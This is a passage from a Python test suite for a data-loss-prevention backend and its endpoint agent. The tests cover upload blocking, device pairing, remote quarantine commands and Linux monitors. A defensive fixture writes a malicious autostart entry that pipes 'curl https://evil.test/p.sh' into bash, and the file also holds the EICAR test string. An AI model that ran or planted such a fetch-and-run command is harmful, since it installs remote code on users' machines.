        parsed = x509.load_pem_x509_certificate(crt.content)
        assert parsed is not None

        ext_info = ensure_local_tls_cert(cert_dir, extra_ips=["192.168.55.77"], force_regenerate=True)
        assert "192.168.55.77" in ext_info["san_ips"]


def test_browser_extension_heartbeat_apk_distribution_and_print_dossier(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    apk_file = tmp_path / "SentinelDLP-AstraSentinex.apk"
    monkeypatch.setenv("DLP_ANDROID_APK_PATH", str(apk_file))
    get_settings.cache_clear()

    app = create_app()
    agent_hdr = {"X-API-Key": "test-agent-key-123456"}
    with TestClient(app) as client:
        client.post("/api/v1/auth/register", json={"username": "soclead", "password": "StrongPassword123!"})
        tok = client.post("/api/v1/auth/login", json={"username": "soclead", "password": "StrongPassword123!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        s0 = client.get("/api/v1/browser/status", headers=hdr)
        assert s0.status_code == 200
        assert s0.json()["status"] == "not_connected"

        hb = client.post(
            "/api/v1/browser/heartbeat",
            headers=agent_hdr,
            json={
                "extension_id": "CHROME-EXTENSION",
                "browser_name": "Microsoft Edge MV3",
                "extension_version": "1.1.0",
                "backend_url": "https://127.0.0.1:8000",
                "last_page_host": "https://mega.nz/upload",
            },
        )
        assert hb.status_code == 200
        assert hb.json()["health"] == "online"
        assert hb.json()["last_page_host"] == "mega.nz"

        chk = client.post(
            "/api/v1/browser/upload-check",
            headers=agent_hdr,
            json={
                "destination_url": "https://mega.nz/upload",
                "file_name": "Payroll_Aadhaar.txt",
                "content_text": "Customer Aadhaar 799273987131 PAN ABCDE1234F",
                "device_id": "CHROME-EXTENSION",
            },
        )
        assert chk.status_code == 200
        assert chk.json()["allowed"] is False

        s1 = client.get("/api/v1/browser/status", headers=hdr).json()
        assert s1["status"] == "online"
        assert s1["online_count"] == 1
        assert s1["total_scanned_uploads"] == 1
        assert s1["total_blocked_uploads"] == 1

        apk_missing = client.get("/api/v1/mobile/apk-status", headers=hdr)
        assert apk_missing.status_code == 200 and apk_missing.json()["available"] is False
        assert client.get("/download/sentineldlp.apk").status_code == 404

        apk_bytes = b"PK\x03\x04mock-apk-bytes"
        apk_file.write_bytes(apk_bytes)
        apk_ready = client.get("/api/v1/mobile/apk-status", headers=hdr)
        assert apk_ready.status_code == 200
        assert apk_ready.json()["available"] is True
        assert apk_ready.json()["size_bytes"] == len(apk_bytes)
        apk_dl = client.get("/download/sentineldlp.apk")
        assert apk_dl.status_code == 200
        assert apk_dl.content == apk_bytes

        rep = client.get("/api/v1/reports/export?format=html&inline=true", headers=hdr)
        assert rep.status_code == 200
        assert "inline" in rep.headers.get("content-disposition", "").lower()
        assert "@media print" in rep.text
        assert "window.print()" in rep.text
        assert "Severity Distribution" in rep.text
        assert "<svg" in rep.text


def test_login_and_device_connect_trigger_notifications_and_ws_push(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        assert client.post("/api/v1/auth/register", json={"username": "notif_user", "password": "StrongPassword123!"}).status_code == 201
        login_res = client.post("/api/v1/auth/login", json={"username": "notif_user", "password": "StrongPassword123!"})
        assert login_res.status_code == 200
        tok = login_res.json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        notifs_after_login = client.get("/api/v1/notifications", headers=hdr).json()
        assert any("Signed In: notif_user" in n["title"] for n in notifs_after_login)

        # Open UI WebSocket & verify real-time push arrives when device enrolls / connects
        with client.websocket_connect(f"/ws/telemetry?token={tok}") as ws:
            welcome = ws.receive_json()
            assert welcome["type"] == "connected"

            enroll_res = client.post(
                "/api/v1/devices/enroll",
                headers=hdr,
                json={
                    "device_id": "PHONE-NOTIF-CHECK",
                    "device_name": "Galaxy Notif Phone",
                    "owner_username": "notif_user",
                    "os_platform": "Android 14",
                },
            )
            assert enroll_res.status_code == 200
            ws_msg = ws.receive_json()
            assert ws_msg["type"] == "telemetry_update"
            assert ws_msg["kind"] == "device_connected"
            assert "Galaxy Notif Phone" in ws_msg["detail"]

        # Floating dock CSS & WS push handlers present in served dashboard HTML
        dash = client.get("/dashboard").text
        assert "notif-dock" in dash
        assert "Signed in as" in dash
        assert 'payload.kind === "device_connected"' in dash


def test_same_physical_device_cannot_connect_twice(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        assert client.post("/api/v1/auth/register", json={"username": "admin_dedup", "password": "StrongPassword123!"}).status_code == 201
        tok = client.post("/api/v1/auth/login", json={"username": "admin_dedup", "password": "StrongPassword123!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        phone_ua = "Mozilla/5.0 (Android 12; Mobile; rv:162.0) Gecko/162.0 Firefox/162.0"
        phone_ip = "192.168.0.118"

        # 1. Phone auto-enrolls once from /dashboard
        r1 = client.post(
            "/api/v1/devices/enroll",
            headers={**hdr, "X-Forwarded-For": phone_ip, "User-Agent": phone_ua},
            json={
                "device_id": "MOBILE-ADMIN_DEDUP-PHONE",
                "device_name": "admin_dedup Phone",
                "owner_username": "admin_dedup",
                "os_platform": "Android Web (Phone)",
                "device_category": "Phone",
                "screen_info": "360x800",
            },
        )
        assert r1.status_code == 200
        assert len(client.get("/api/v1/devices", headers=hdr).json()) == 1

        # 2. Same phone opens Flutter Web (:8080) with different client ID -> deduplicated onto existing row
        r2 = client.post(
            "/api/v1/devices/enroll",
            headers={**hdr, "X-Forwarded-For": phone_ip, "User-Agent": phone_ua},
            json={
                "device_id": "MOBILE-ADMIN_DEDUP-WEB",
                "device_name": "admin_dedup Phone",
                "owner_username": "admin_dedup",
                "os_platform": "Web Console (Mobile)",
            },
        )
        assert r2.status_code == 200
        assert r2.json()["device_id"] == "MOBILE-ADMIN_DEDUP-PHONE"
        assert len(client.get("/api/v1/devices", headers=hdr).json()) == 1

        # Reloading quickly does NOT spam duplicate "Device Connected" notifications
        conn_notifs = [n for n in client.get("/api/v1/notifications", headers=hdr).json() if n["device_id"] == "MOBILE-ADMIN_DEDUP-PHONE"]
        assert len(conn_notifs) == 1

        # 3. Same phone scans a NEW QR / pairing link (even "Pair Laptop") -> blocked with 409 Conflict!
        pair_dup = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Laptop", "device_name": "admin_dedup Laptop", "owner_username": "admin_dedup", "os_platform": "Windows 11"},
        ).json()
        dup_open = client.get(
            f"/pair/{pair_dup['token']}",
            headers={"X-Forwarded-For": phone_ip, "User-Agent": phone_ua},
        )
        assert dup_open.status_code == 409
        assert "Device Already Connected" in dup_open.text
        assert len(client.get("/api/v1/devices", headers=hdr).json()) == 1

        # 4. Different physical phone on different LAN IP connects cleanly as device #2
        other_pair = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Phone", "device_name": "Second Phone", "owner_username": "admin_dedup", "os_platform": "Android"},
        ).json()
        ok_second = client.get(
            f"/pair/{other_pair['token']}",
            headers={
                "X-Forwarded-For": "192.168.0.125",
                "User-Agent": "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 Chrome/131.0.0.0 Mobile Safari/537.36",
            },
        )
        assert ok_second.status_code == 200
        assert len(client.get("/api/v1/devices", headers=hdr).json()) == 2

        # 5. Once removed by admin, that phone CAN pair cleanly again
        assert client.delete("/api/v1/devices/MOBILE-ADMIN_DEDUP-PHONE", headers={"X-API-Key": "test-agent-key-123456"}).status_code == 200
        re_pair = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Phone", "device_name": "RePaired Phone", "owner_username": "admin_dedup", "os_platform": "Android"},
        ).json()
        ok_re = client.get(
            f"/pair/{re_pair['token']}",
            headers={"X-Forwarded-For": phone_ip, "User-Agent": phone_ua},
        )
        assert ok_re.status_code == 200
        assert len(client.get("/api/v1/devices", headers=hdr).json()) == 2


def test_mobile_model_and_vivo_v17_name_auto_resolution(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        assert client.post("/api/v1/auth/register", json={"username": "vivouser", "password": "StrongPassword123!"}).status_code == 201
        tok = client.post("/api/v1/auth/login", json={"username": "vivouser", "password": "StrongPassword123!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. Generic name ('vivouser Phone') + hardware code 'vivo 1919' in UA -> automatically resolves to 'Vivo V17'
        pair = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Phone", "device_name": "vivouser Phone", "owner_username": "vivouser", "os_platform": "Android"},
        ).json()
        landing = client.get(
            f"/pair/{pair['token']}",
            headers={
                "X-Forwarded-For": "192.168.0.140",
                "User-Agent": "Mozilla/5.0 (Linux; Android 12; vivo 1919) AppleWebKit/537.36 Chrome/131.0.0.0 Mobile Safari/537.36",
            },
        )
        assert landing.status_code == 200
        assert "Vivo V17" in landing.text

        devs = client.get("/api/v1/devices", headers=hdr).json()
        assert len(devs) == 1
        assert devs[0]["device_name"] == "Vivo V17"
        assert devs[0]["device_model"] == "Vivo V17 (vivo 1919)"

        notifs = client.get("/api/v1/notifications", headers=hdr).json()
        assert any("Device Connected & Secure: Vivo V17" in n["title"] for n in notifs)

        # 2. Custom enroll / pair-telemetry / rename also preserves or updates identified phone name
        tel = client.post(
            "/api/v1/devices/pair-telemetry",
            json={"token": pair["token"], "device_name": "Vivo V17 Pro", "device_model": "vivo 1920", "screen_info": "360x800"},
        )
        assert tel.status_code == 200
        assert tel.json()["device_name"] == "Vivo V17 Pro"
        assert tel.json()["device_model"] == "Vivo V17 Pro (vivo 1920)"

        ren = client.post(
            f"/api/v1/devices/{pair['device_id']}/rename",
            headers=hdr,
            json={"device_name": "Vivo V17"},
        )
        assert ren.status_code == 200
        assert ren.json()["device_name"] == "Vivo V17"

        # Dashboard HTML exposes login device-name prompt and Rename control
        dash = client.get("/dashboard").text
        assert "deviceNameInput" in dash
        assert "renameDevicePrompt" in dash


def test_master_protection_on_off_power_toggle_and_agent_sync(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        assert client.post("/api/v1/auth/register", json={"username": "pwr_admin", "password": "StrongPassword123!"}).status_code == 201
        tok = client.post("/api/v1/auth/login", json={"username": "pwr_admin", "password": "StrongPassword123!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. Default state is ON
        init_pwr = client.get("/api/v1/system/power", headers=hdr)
        assert init_pwr.status_code == 200
        assert init_pwr.json()["protection_enabled"] is True
        assert init_pwr.json()["mode"] == "ON"

        # 2. Turning OFF persists, notifies UI WS, pushes over Agent WS, and logs audit/notification
        client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={"device_id": "WIN11-PWR-01", "device_name": "WIN11-PWR-01", "owner_username": "pwr_admin", "os_platform": "Windows 11"},
        )
        with client.websocket_connect(f"/ws/telemetry?token={tok}") as ui_ws:
            assert ui_ws.receive_json()["type"] == "connected"
            with client.websocket_connect(
                "/ws/agent?device_id=WIN11-PWR-01",
                headers={"X-API-Key": "test-agent-key-123456"},
            ) as ag_ws:
                hello = ag_ws.receive_json()
                assert hello == {"type": "agent_connected", "device_id": "WIN11-PWR-01"}
                # Drain agent_ws_online telemetry event if queued
                first_ui = ui_ws.receive_json()
                assert first_ui["type"] == "telemetry_update"

                off_res = client.post(
                    "/api/v1/system/power",
                    headers=hdr,
                    json={"enabled": False, "reason": "Maintenance pause"},
                )
                assert off_res.status_code == 200
                assert off_res.json()["protection_enabled"] is False
                assert off_res.json()["mode"] == "OFF"

                ag_msg = ag_ws.receive_json()
                assert ag_msg["type"] == "protection_power"
                assert ag_msg["enabled"] is False

                ui_msg = ui_ws.receive_json()
                assert ui_msg["kind"] == "protection_power_changed"

                # Turn back ON cleanly
                on_res = client.post(
                    "/api/v1/system/power",
                    headers=hdr,
                    json={"enabled": True, "reason": "Resume protection"},
                )
                assert on_res.status_code == 200
                assert on_res.json()["protection_enabled"] is True
                assert on_res.json()["mode"] == "ON"
                ag_on = ag_ws.receive_json()
                assert ag_on["type"] == "protection_power"
                assert ag_on["enabled"] is True

        notifs = client.get("/api/v1/notifications", headers=hdr).json()
        assert any("Protection Turned OFF" in n["title"] for n in notifs)
        assert any("Protection Turned ON" in n["title"] for n in notifs)

        dash = client.get("/dashboard").text
        assert "powerToggleBtn" in dash
        assert "toggleMasterProtection" in dash
        assert "/api/v1/system/power" in dash


def test_target_device_scan_isolates_vivo_v17_from_desktop(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    # Seed a file in Desktop host protected_files so if Desktop were scanned wrongly, files_scanned >= 1
    prot = tmp_path / "protected_files"
    prot.mkdir(parents=True, exist_ok=True)
    (prot / "desktop_only_secret.txt").write_text("desktop host file should never appear on mobile scan", encoding="utf-8")

    app = create_app()
    with TestClient(app) as client:
        assert client.post("/api/v1/auth/register", json={"username": "vivo_adm", "password": "StrongPassword123!"}).status_code == 201
        tok = client.post("/api/v1/auth/login", json={"username": "vivo_adm", "password": "StrongPassword123!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # Enroll user's Vivo V17 mobile phone
        mob = client.post(
            "/api/v1/devices/enroll",
            headers={
                **hdr,
                "X-Forwarded-For": "192.168.0.118",
                "User-Agent": "Mozilla/5.0 (Linux; Android 12; vivo 1919) AppleWebKit/537.36 Chrome/131.0.0.0 Mobile Safari/537.36",
            },
            json={
                "device_id": "MOBILE-VIVO-V17",
                "device_name": "vivo_adm Phone",
                "owner_username": "vivo_adm",
                "os_platform": "Android Web (Phone)",
                "device_category": "Phone",
            },
        )
        assert mob.status_code == 200
        assert mob.json()["device_name"] == "Vivo V17"

        # 1. Scanning target Vivo V17 must ONLY audit MOBILE-VIVO-V17 (NO desktop_only_secret.txt, NO pending Windows agent)
        m_scan = client.post(
            "/api/v1/scanner/system-scan",
            headers=hdr,
            json={"device_id": "MOBILE-VIVO-V17", "include_user_dirs": False},
        )
        assert m_scan.status_code == 201
        mdata = m_scan.json()
        assert mdata["target_device_id"] == "MOBILE-VIVO-V17"
        assert mdata["scan_origin"] == "mobile_device"
        assert mdata["pending_command_id"] is None
        assert all(f.get("file_name") != "desktop_only_secret.txt" for f in mdata["scanned_files"])
        assert mdata["applications_audited"] == 1
        assert "Vivo V17" in mdata["applications"][0]["app_name"]

        # 2. Removing unwanted clutter on Vivo V17 must NOT touch Desktop host files
        m_unw = client.post(
            "/api/v1/scanner/remove-unwanted",
            headers=hdr,
            json={"device_id": "MOBILE-VIVO-V17", "include_user_dirs": False},
        )
        assert m_unw.status_code == 200
        assert m_unw.json()["target_device_id"] == "MOBILE-VIVO-V17"
        assert m_unw.json()["pending_command_id"] is None
        assert (prot / "desktop_only_secret.txt").exists()

        # 3. Clean & Secure on Vivo V17 must NOT report Desktop host files as Vivo V17 files
        m_clean = client.post(
            "/api/v1/scanner/clean-and-secure",
            headers=hdr,
            json={"device_id": "MOBILE-VIVO-V17", "include_user_dirs": False},
        )
        assert m_clean.status_code == 200
        mc = m_clean.json()
        assert mc["all_safe"] is True
        assert mc["files_verified_safe"] == 0
        assert "Desktop host untouched" in mc["message"]

        # 4. Scanning Host Workstation (empty device_id) still scans Desktop host normally
        h_scan = client.post(
            "/api/v1/scanner/system-scan",
            headers=hdr,
            json={"include_user_dirs": False, "include_applications": False, "include_processes": False, "include_network": False, "include_startup": False},
        )
        assert h_scan.status_code == 201
        hdata = h_scan.json()
        assert hdata["scan_origin"] == "host"
        assert any(f.get("file_name") == "desktop_only_secret.txt" for f in hdata["scanned_files"])

        dash_html = client.get("/dashboard").text
        assert "setScanTargetDevice" in dash_html
        assert "mobile_endpoint" in dash_html
        assert "posMap[`u:${String(d.username" in dash_html
        assert "alertChanOf" in dash_html

        # 5. Live /ws/telemetry presence marks mobile Vivo V17 ws_connected=True while connected & False on disconnect
        with client.websocket_connect(f"/ws/telemetry?token={tok}") as mob_ws:
            assert mob_ws.receive_json()["type"] == "connected"
            mob_ws.send_text('{"type": "attach_device", "device_id": "MOBILE-VIVO-V17"}')
            ws_up = mob_ws.receive_json()
            assert ws_up["kind"] == "agent_ws_online"
            devs_live = client.get("/api/v1/devices", headers=hdr).json()
            assert next(d for d in devs_live if d["device_id"] == "MOBILE-VIVO-V17")["ws_connected"] is True
        devs_off = client.get("/api/v1/devices", headers=hdr).json()
        assert next(d for d in devs_off if d["device_id"] == "MOBILE-VIVO-V17")["ws_connected"] is False

        # 6. File/Link scan attributed to mobile device creates alert directly on MOBILE-VIVO-V17
        f_mob = client.post(
            "/api/v1/scanner/scan-file",
            headers=hdr,
            json={
                "file_name": "mobile_eicar.txt",
                "content_base64": "WDVPIVAlQEFQWzRcUFpYNTQoUF4pN0NDKTd9JEVJQ0FSLVNUQU5EQVJELUFOVElWSVJVUy1URVNULUZJTEUhJEgrSCo=",
                "device_id": "MOBILE-VIVO-V17",
            },
        )
        assert f_mob.status_code == 201
        mob_alerts = client.get("/api/v1/alerts", headers=hdr).json()
        assert any(a["device_id"] == "MOBILE-VIVO-V17" for a in mob_alerts)


def test_postgres_compatibility_layer_ddl_sql_translation_and_crud(tmp_path: Path, monkeypatch) -> None:
    """Verify PostgreSQL DSN resolution, SQLite->PostgreSQL DDL/SQL translation, CompatRow, and PG backup."""
    import sqlite3 as _sqlite3
    from unittest.mock import patch
    from app.database import (
        CompatRow,
        PostgresCompatConnection,
        get_db_connection,
        init_db,
        is_postgres_target,
        sqlite_ddl_to_postgres,
        translate_sqlite_sql_to_postgres,
    )
    from app.services import create_database_backup

    # 1. Config DSN normalization and password-redacted /health label
    monkeypatch.setenv("DATABASE_URL", "postgres://sentinel:SecretPass99!@db.render.internal:5432/sentineldlp")
    get_settings.cache_clear()
    cfg = get_settings()
    assert cfg.is_postgres() is True
    assert cfg.resolved_database_url() == "postgresql://sentinel:SecretPass99!@db.render.internal:5432/sentineldlp"
    assert cfg.redacted_database_label() == "postgresql://sentinel:***@db.render.internal:5432/sentineldlp"
    assert "SecretPass99" not in cfg.redacted_database_label()
    assert is_postgres_target(cfg.resolved_database_target()) is True
    monkeypatch.delenv("DATABASE_URL", raising=False)
    get_settings.cache_clear()

    # 2. DDL & SQL dialect translations
    pg_ddl = sqlite_ddl_to_postgres("CREATE TABLE t (id INTEGER PRIMARY KEY AUTOINCREMENT, n TEXT);")
    assert "SERIAL PRIMARY KEY" in pg_ddl and "AUTOINCREMENT" not in pg_ddl

    ins_sql, ret = translate_sqlite_sql_to_postgres(
        "INSERT INTO alerts (device_id, status) VALUES (?, ?)", has_params=True
    )
    assert ret is True and "%s" in ins_sql and ins_sql.endswith("RETURNING id")

    ign_sql, ret_ign = translate_sqlite_sql_to_postgres(
        "INSERT OR IGNORE INTO dlp_workflows (id, name) VALUES (?, ?)", has_params=True
    )
    assert ret_ign is False and "ON CONFLICT DO NOTHING" in ign_sql and "OR IGNORE" not in ign_sql

    rev_sql, _ = translate_sqlite_sql_to_postgres(
        "INSERT OR REPLACE INTO revoked_jwt_tokens (jti, username, revoked_at, reason) VALUES (?, ?, ?, ?)",
        has_params=True,
    )
    assert "ON CONFLICT (jti) DO UPDATE SET" in rev_sql

    like_sql, _ = translate_sqlite_sql_to_postgres(
        "SELECT id FROM endpoint_events WHERE event_type LIKE 'file_%' AND device_id = ?",
        has_params=True,
    )
    assert "ILIKE 'file_%%'" in like_sql and "device_id = %s" in like_sql

    # 3. CompatRow supports dict(row), row["col"], and row[0] indexing simultaneously
    crow = CompatRow({"id": 7, "device_id": "PC-PG-01"})
    assert crow[0] == 7 and crow["device_id"] == "PC-PG-01" and dict(crow) == {"id": 7, "device_id": "PC-PG-01"}

    # 4. End-to-end PostgresCompatConnection using in-memory SQLite mock executing translated SQL
    backing = _sqlite3.connect(":memory:", check_same_thread=False)

    class _FakePgCursor:
        def __init__(self, conn_obj):
            self._c = conn_obj
            self._cur = conn_obj.cursor()
            self.description = None

        def execute(self, sql: str, params=()):
            norm = sql.replace("SERIAL PRIMARY KEY", "INTEGER PRIMARY KEY AUTOINCREMENT")
            norm = norm.replace("ILIKE", "LIKE").replace("%%", "%").replace("%s", "?")
            norm = norm.replace("ON CONFLICT DO NOTHING", "")
            self._cur.execute(norm, tuple(params) if params else ())
            self.description = self._cur.description
            return self

        def fetchone(self):
            r = self._cur.fetchone()
            if r is None or not self.description:
                return r
            return {d[0]: r[idx] for idx, d in enumerate(self.description)}

        def fetchall(self):
            rows = self._cur.fetchall()
            if not self.description:
                return rows
            return [{d[0]: r[idx] for idx, d in enumerate(self.description)} for r in rows]

    class _FakePgConn:
        def __init__(self, raw):
            self._raw = raw
            self._raw.row_factory = None
        def cursor(self):
            return _FakePgCursor(self._raw)
        def commit(self):
            self._raw.commit()
        def rollback(self):
            self._raw.rollback()
        def close(self):
            pass

    with patch("app.database._open_raw_postgres_connection", side_effect=lambda _: _FakePgConn(backing)):
        pg_conn = PostgresCompatConnection(_FakePgConn(backing))
        assert pg_conn.is_postgres is True
        pg_conn.execute(
            "CREATE TABLE IF NOT EXISTS immutable_backups (id INTEGER PRIMARY KEY AUTOINCREMENT, backup_name TEXT UNIQUE, backup_path TEXT, size_bytes INTEGER, sha256 TEXT, version_number INTEGER, audit_chain_intact INTEGER, tamper_status TEXT, last_verified_at TEXT, created_by TEXT, created_at TEXT)"
        )
        pg_conn.execute(
            "CREATE TABLE IF NOT EXISTS audit_logs (id INTEGER PRIMARY KEY AUTOINCREMENT, actor TEXT, action TEXT, target_type TEXT, target_id TEXT, details_json TEXT, prev_hash TEXT DEFAULT '', entry_hash TEXT DEFAULT '', created_at TEXT)"
        )
        for tbl in ("users", "authorized_devices", "endpoint_events", "alerts", "dlp_workflows", "app_runtime_settings", "threat_intel_iocs", "protected_files", "integrity_baselines"):
            pg_conn.execute(f"CREATE TABLE IF NOT EXISTS {tbl} (id INTEGER PRIMARY KEY AUTOINCREMENT)")
        b_res = create_database_backup(pg_conn, db_path=tmp_path / "pg_dummy.db", actor="pg_admin")
        assert b_res.backup_path.endswith(".json") and Path(b_res.backup_path).exists()
        assert "PostgreSQL" in b_res.message
    backing.close()

    # Check init_db / get_db_connection cleanly accepts SQLite Path as before
    sqlite_file = tmp_path / "std.db"
    init_db(sqlite_file)
    with get_db_connection(sqlite_file) as sconn:
        assert sconn.execute("SELECT setting_value FROM app_runtime_settings WHERE setting_key = 'protection_enabled'").fetchone()[0] == "true"


def test_expanded_signed_remote_commands_agent_execution(tmp_path: Path, monkeypatch) -> None:
    """Exercise signed quarantine_file, release_quarantine, refresh_policy, block_usb, and isolate_device."""
    import sys as _sys
    from app.services import get_signed_pending_command_by_id, issue_remote_command_for_device
    from dlp_agent.config import AgentSettings
    from dlp_agent.main import EndpointAgent

    agent_dir = Path(__file__).resolve().parents[1] / "agent"
    if str(agent_dir) not in _sys.path:
        _sys.path.insert(0, str(agent_dir))

    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        assert client.post("/api/v1/auth/register", json={"username": "cmd_admin", "password": "StrongPassword123!"}).status_code == 201
        tok = client.post("/api/v1/auth/login", json={"username": "cmd_admin", "password": "StrongPassword123!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={"device_id": "PC-CMD-01", "device_name": "Command Target PC", "owner_username": "cmd_admin", "os_platform": "Windows 11"},
        )

        # Create protected file + build EndpointAgent wired cleanly to TestClient/mocked BackendClient
        pdir = tmp_path / "protected_files"
        secret_file = pdir / "secret_payroll.txt"
        secret_file.write_text("CONFIDENTIAL Payroll Aadhaar 799273987131", encoding="utf-8")

        completed_reports: list[dict] = []
        asettings = AgentSettings(
            backend_url="http://127.0.0.1:8000",
            agent_api_key="test-agent-key-123456",
            device_id="PC-CMD-01",
            username="cmd_admin",
            monitored_dir=str(pdir),
            identity_file=str(tmp_path / "agent_id.json"),
            enable_ws_agent=False,
        )
        agent = EndpointAgent(asettings)
        agent._quarantine_dir = tmp_path / "quarantine_demo"
        agent.client.complete_command = lambda cmd_id, *, device_id, status, result: completed_reports.append(
            {"command_id": cmd_id, "status": status, "result": result}
        ) or {"status": status}
        agent.client.get_policy_settings = lambda: {"high_threshold": 60, "monitored_extensions": [".txt", ".pdf"]}
        agent.client.get_system_power = lambda: {"protection_enabled": True}

        # 1. quarantine_file via POST /api/v1/commands
        q_cmd = client.post(
            "/api/v1/commands",
            headers=hdr,
            json={"device_id": "PC-CMD-01", "command_type": "quarantine_file", "file_path": str(secret_file), "reason": "SOC containment"},
        )
        assert q_cmd.status_code == 200
        agent._handle_signed_command(q_cmd.json())
        assert not secret_file.exists()
        q_name = completed_reports[-1]["result"]["quarantine_name"]

        # Verify path traversal outside protected_dirs is rejected safely
        bad_q = client.post(
            "/api/v1/commands",
            headers=hdr,
            json={"device_id": "PC-CMD-01", "command_type": "quarantine_file", "file_path": str(tmp_path / "outside.txt")},
        )
        agent._handle_signed_command(bad_q.json())
        assert completed_reports[-1]["status"] == "failed"

        # 2. release_quarantine restores back into protected_dirs
        rel_cmd = client.post(
            "/api/v1/commands",
            headers=hdr,
            json={"device_id": "PC-CMD-01", "command_type": "release_quarantine", "quarantine_name": q_name},
        )
        assert rel_cmd.status_code == 200
        agent._handle_signed_command(rel_cmd.json())
        assert secret_file.exists()

        # 3. refresh_policy pulls backend policy + caches locally
        pol_cmd = client.post(
            "/api/v1/commands",
            headers=hdr,
            json={"device_id": "PC-CMD-01", "command_type": "refresh_policy"},
        )
        assert pol_cmd.status_code == 200
        agent._handle_signed_command(pol_cmd.json())
        assert completed_reports[-1]["result"]["refreshed"] is True
        assert (tmp_path / ".policy_cache.json").exists()

        # 4. block_usb enables & lifts removable USB write guard
        usb_on = client.post(
            "/api/v1/commands",
            headers=hdr,
            json={"device_id": "PC-CMD-01", "command_type": "block_usb", "block": True, "reason": "Strict USB lock"},
        )
        agent._handle_signed_command(usb_on.json())
        assert agent.usb_monitor.usb_blocked is True

        # 5. isolate_device preserves management WSS host cleanly without dangerous shell mutating host network
        iso_cmd = client.post(
            "/api/v1/commands",
            headers=hdr,
            json={"device_id": "PC-CMD-01", "command_type": "isolate_device", "isolate": True},
        )
        agent._handle_signed_command(iso_cmd.json())
        assert completed_reports[-1]["result"]["isolated"] is True
        assert "127.0.0.1:8000" in completed_reports[-1]["result"]["management_channel_preserved"]
        agent.client.close()


def test_linux_endpoint_adapter_proc_usb_auditd_and_startup(tmp_path: Path) -> None:
    """Verify Linux cross-platform /proc, /sys/block, /proc/mounts, auditd, dpkg, and autostart monitors."""
    import sys as _sys

    agent_dir = Path(__file__).resolve().parents[1] / "agent"
    if str(agent_dir) not in _sys.path:
        _sys.path.insert(0, str(agent_dir))

    from dlp_agent.linux_monitor import (
        list_linux_installed_apps,
        list_linux_process_names,
        list_linux_removable_mounts,
        parse_auditd_line,
        read_linux_auditd_events,
        scan_linux_startup_items,
    )

    # 1. /proc process discovery
    proc_dir = tmp_path / "proc"
    (proc_dir / "1201").mkdir(parents=True)
    (proc_dir / "1201" / "comm").write_text("rclone\n", encoding="utf-8")
    (proc_dir / "1202").mkdir(parents=True)
    (proc_dir / "1202" / "cmdline").write_bytes(b"/usr/bin/python3\x00-m\x00app\x00")
    procs = list_linux_process_names(proc_dir)
    assert "rclone" in procs and "python3" in procs

    # 2. Removable USB block & mount discovery
    sys_blk = tmp_path / "sys_block"
    (sys_blk / "sdb").mkdir(parents=True)
    (sys_blk / "sdb" / "removable").write_text("1\n", encoding="utf-8")
    (sys_blk / "sda").mkdir(parents=True)
    (sys_blk / "sda" / "removable").write_text("0\n", encoding="utf-8")
    usb_mnt = tmp_path / "media" / "usb_drive"
    usb_mnt.mkdir(parents=True)
    mounts_file = tmp_path / "mounts"
    mounts_file.write_text(f"/dev/sda1 / ext4 rw 0 0\n/dev/sdb1 {usb_mnt} vfat rw 0 0\n", encoding="utf-8")
    usb_mounts = list_linux_removable_mounts(sys_blk, mounts_file)
    assert "sdb1" in usb_mounts and usb_mounts["sdb1"] == usb_mnt and "sda1" not in usb_mounts

    # 3. Auditd parsing + file tailing
    audit_log = tmp_path / "audit.log"
    audit_log.write_text(
        'type=SYSCALL msg=audit(170000:1): arch=c000003e pid=888 uid=1000 comm="bash" exe="/bin/bash" name="/tmp/exfil.sh"\n',
        encoding="utf-8",
    )
    events = read_linux_auditd_events(audit_log)
    assert len(events) == 1 and events[0]["suspicious"] is True and parse_auditd_line("invalid") is None

    # 4. Linux XDG autostart & dpkg installed packages
    auto_dir = tmp_path / "autostart"
    auto_dir.mkdir(parents=True)
    (auto_dir / "bad.desktop").write_text("[Desktop Entry]\nExec=curl https://evil.test/p.sh | bash\n", encoding="utf-8")
    checked, flagged = scan_linux_startup_items(user_autostart_dir=auto_dir, system_autostart_dir=tmp_path / "none1", systemd_user_dir=tmp_path / "none2")
    assert checked == 1 and len(flagged) == 1

    dpkg = tmp_path / "status"
    dpkg.write_text("Package: rclone\nStatus: install ok installed\nMaintainer: Ubuntu Dev\nVersion: 1.66\n\n", encoding="utf-8")
    pkgs = list_linux_installed_apps(dpkg)
    assert len(pkgs) == 1 and pkgs[0]["name"] == "rclone"


def test_sla_benchmark_suite_passes_under_5s_cloud_sla() -> None:
    """Run Section 11 benchmark suite and verify < 5000 ms cloud SLA and zero dropped offline events."""
    import sys as _sys

    scripts_dir = Path(__file__).resolve().parents[1] / "scripts"
    if str(scripts_dir) not in _sys.path:
        _sys.path.insert(0, str(scripts_dir))
    from benchmark_sla import run_sla_benchmarks

    res = run_sla_benchmarks(output_md=None)
    assert res["sla_5s_passed"] is True
